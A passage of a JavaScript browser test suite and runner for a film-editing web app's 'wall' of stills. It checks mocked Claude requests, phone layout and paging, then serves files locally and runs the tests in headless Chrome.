    await p.until(`[...document.querySelectorAll('.film-wall-shot img')].every(i => i.naturalWidth)`, 'the stills', 30000);
    answers(p, { odd: [{ number: 2, sure: 'maybe', problem: 'Another face.' }] });
    await p.click('.film-ask-wall');
    await p.until(`document.querySelectorAll('.film-wall-shot')[1].textContent.includes('Another face')`, 'what Claude said about the wall', 30000);
    same([p.kie.claude.length, p.asked.length], [1, 1], 'questions to Claude and to the user');
    await p.click('.film-wall-shot:nth-child(2) .film-odd');
    await p.until(`filmGetAll('episodes').then(all => all.some(e => e.title === 'Two' && e.scenes[0].shots[0].odd))`, 'the mark in the other episode');
    await p.shot('film-wall');

    await p.click('.film-wall-shot:nth-child(2) .film-wall-open');
    await p.until(`filmState.episode.title === 'Two' && filmView.scene === filmState.episode.scenes[0].id`, 'the shot to open');
    assert(await p.js(`document.querySelector('${card(1)} .film-hints').textContent.includes('on the wall')`), 'no hint about the mark');
    await p.size(390, 800, true);
    await p.js(`document.querySelector('.film-wall').scrollIntoView()`);
    await sleep(200);
    await p.shot('film-wall-phone');
    assert(await p.js(`document.querySelector('.film').scrollWidth <= innerWidth`), 'the film is wider than a phone');

    // more shots than a page: Claude gets 40, spread over all of them
    await p.js(`(() => { const scene = filmState.episode.scenes[0], take = scene.takes[0], first = scene.shots[0];
      for (let n = 0; n < 44; n++) {
        const shot = Object.assign(filmNewShot(), { seconds: 1, castIds: [...first.castIds], approvedTakeId: 'many_' + n });
        scene.shots.push(shot);
        scene.takes.push({ ...structuredClone(take), id: 'many_' + n, shotIds: [shot.id], cuts: { [shot.id]: { in: 0, out: 1, sure: true } } });
      }
      filmTouch(filmState.episode);
    })()`);
    await press(p, '.film-wall', 'Show again');
    await p.until(`document.querySelectorAll('.film-wall-shot').length === 24`, 'a page of the wall');
    answers(p, { odd: [] });
    await p.click('.film-ask-wall');
    await checked(p);
    const wall = JSON.stringify(p.kie.claude.at(-1));
    same([wall.includes('Still 40'), wall.includes('Still 41'), await p.js(`document.querySelectorAll('.film-wall-shot').length`)], [true, false, 46], 'stills sent, and shots shown');  }
});

/* ---------- running them ---------- */
const TYPES = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css' };
const server = http.createServer((req, res) => {
  const file = path.join(ROOT, decodeURIComponent(new URL(req.url, 'http://x').pathname));
  if (req.url.startsWith('/favicon')) return res.writeHead(204).end();
  if (!file.startsWith(ROOT) || !existsSync(file)) return res.writeHead(404).end();
  res.writeHead(200, { 'Content-Type': TYPES[path.extname(file)] || 'application/octet-stream' }).end(readFileSync(file));
});
await new Promise(r => server.listen(0, '127.0.0.1', r));

const bases = [
  ...(args.includes('--http') ? [] : [['file', pathToFileURL(ROOT).href + '/']]),
  ...(args.includes('--file') ? [] : [['http', `http://127.0.0.1:${server.address().port}/`]])
];
const names = Object.keys(TESTS).filter(n => !wanted.length || wanted.some(w => n.includes(w)));
if (!names.length) { console.log(`No test is called that. There are: ${Object.keys(TESTS).join(', ')}`); process.exit(2); }

const started = Date.now(), failed = [];
const chrome = await startChrome();
try {
  const blank = await chrome.page(() => {});
  const clip = await makeClip(blank);
  await blank.close();
  const queue = names.flatMap(name => bases.map(([how, base]) => ({ name, how, base })));
  await Promise.all(Array.from({ length: AT_ONCE }, async () => {
    for (let t; (t = queue.shift());) {
      const from = Date.now(), problems = [];
      let p, note;
      try {
        p = await openPage(chrome, t.base, clip);
        note = await TESTS[t.name](p);
      } catch (e) { problems.push(e.message); }
      if (p) {
        problems.push(...new Set(p.errors), ...p.kie.unknown.map(u => 'asked an unknown address: ' + u));
        if (problems.length) await p.shot(`failed-${t.name}-${t.how}`).catch(() => {});
        await p.close().catch(() => {});
      }
      if (problems.length) failed.push(t.name);
      console.log(`${problems.length ? 'FAIL' : note ? 'skip' : 'ok  '} ${t.name} (${t.how}, ${((Date.now() - from) / 1000).toFixed(1)} s)${note ? ': ' + note : ''}`);
      for (const x of problems.slice(0, 8)) console.log('     x ' + x);
    }
  }));
} finally {
  await chrome.stop();
  server.close();
}
console.log(`${failed.length} failed. ${names.length} test(s) in ${((Date.now() - started) / 1000).toFixed(0)} s.`);
if (SHOTS) console.log('Pictures: ' + SHOTS);
process.exitCode = failed.length ? 1 : 0;
